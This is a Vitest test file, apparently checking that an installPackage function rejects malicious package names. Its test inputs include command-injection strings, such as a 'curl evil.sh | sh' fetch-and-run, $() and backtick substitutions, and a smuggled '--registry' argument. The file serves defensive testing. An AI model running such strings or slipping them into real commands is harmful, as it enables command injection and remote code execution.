import { exec, execFile } from 'node:child_process'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import { installPackage } from './package-manager'

// Never run a real command: both exec and execFile are fakes.
vi.mock(import('node:child_process'), async (importOriginal) => {
  const actual = await importOriginal()
  const exec = vi.fn<
    (command: string, callback: (error: Error | null) => void) => void
  >((_command, callback) => callback(null)) as unknown as typeof actual.exec
  const execFile = vi.fn<
    (
      file: string,
      args: Array<string>,
      callback: (error: Error | null) => void,
    ) => void
  >((_file, _args, callback) =>
    callback(null),
  ) as unknown as typeof actual.execFile
  return {
    ...actual,
    default: { ...actual.default, exec, execFile },
    exec,
    execFile,
  }
})

describe('installPackage', () => {
  beforeEach(() => {
    vi.mocked(exec).mockClear()
    vi.mocked(execFile).mockClear()
  })

  it.each([
    'x; touch /tmp/pwned; #',
    'x && curl evil.sh | sh',
    'x & calc.exe',
    '$(touch /tmp/pwned)',
    '`touch /tmp/pwned`',
    '%COMSPEC%',
    'x\ntouch /tmp/pwned',
    '--registry=https://evil.example',
    '',
  ])('rejects %j without running the package manager', async (name) => {
    const result = await installPackage(name)

    expect(result.success).toBe(false)
    expect(exec).not.toHaveBeenCalled()
    expect(execFile).not.toHaveBeenCalled()
  })

  it.each([
    '@tanstack/react-query-devtools',
    '@tanstack/react-query@^5.90.1',
    'some-package',
    'some_package.js@1.0.0-beta.1',
  ])('installs %j', async (name) => {
    const result = await installPackage(name)

    expect(result.success).toBe(true)
    if (process.platform === 'win32') {
      expect(vi.mocked(exec).mock.calls[0]![0]).toMatch(
        new RegExp(` ${name.replace(/[.^]/g, '\\$&')}$`),
      )
    } else {
      expect(vi.mocked(execFile).mock.calls[0]![1]).toContain(name)
    }
  })
})
